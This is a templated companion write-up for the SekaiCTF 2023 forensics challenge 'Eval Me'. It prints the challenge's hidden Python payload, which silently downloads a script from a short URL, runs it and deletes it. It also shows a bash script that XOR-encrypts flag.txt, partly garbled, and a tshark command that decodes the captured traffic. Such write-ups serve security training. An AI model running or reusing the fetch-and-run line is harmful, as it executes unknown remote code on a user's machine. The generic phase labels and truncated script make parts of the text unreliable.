# Eval Me Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4AC3213CDA3C089F`
> Repository: project-sekai-ctf/sekaictf-2023
> Original path: forensics/eval-me/solution/README.md
> Source: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/forensics/eval-me/solution/README.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Sekaictf 2023
**Difficulty:** 

## Description

Public sekaictf 2023 write-up for Eval Me Writeup.

## Concept

Public sekaictf 2023 write-up for Eval Me Writeup.

## Objective

Reproduce the documented solution for Eval Me Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3

## Tools

curl, python, pwntools, tshark

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
__import__("subprocess").check_output("(curl -sL https://shorturl.at/fgjvU -o extract.sh && chmod +x extract.sh && bash extract.sh && rm -f extract.sh)>/dev/null 2>&1||true",shell=True)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
#!/bin/bash

FLAG=$(cat flag.txt)

KEY='s3k@1_v3ry_w0w'

# Credit: https://gist.github.com/kaloprominat/8b30cda1c163038e587cee3106547a46
Asc() { printf '%d' "'$1"; }

XOREncrypt(){
    local key="$1" DataIn="$2"
    local ptr DataOut val1 val2 val3

    for (( ptr=0; ptr /dev/null
    done
}

XOREncrypt $KEY $FLAG

exit 0
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
tshark -r capture.pcapng -Y "http and http.request" -T fields -e json.value.string | tr -d "\n" | python3 -c "from pwn import *;from binascii import unhexlify;x=unhexlify(input().strip());print(xor(x,b's3k@1_v3ry_w0w').decode())"
```

## Source

- Repository: `project-sekai-ctf/sekaictf-2023`
- Path: `forensics/eval-me/solution/README.md`
- Commit: `4dc0f1fb2836c64b3a502e2538ba32530996b8c9`
- URL: https://github.com/project-sekai-ctf/sekaictf-2023/blob/4dc0f1fb2836c64b3a502e2538ba32530996b8c9/forensics/eval-me/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
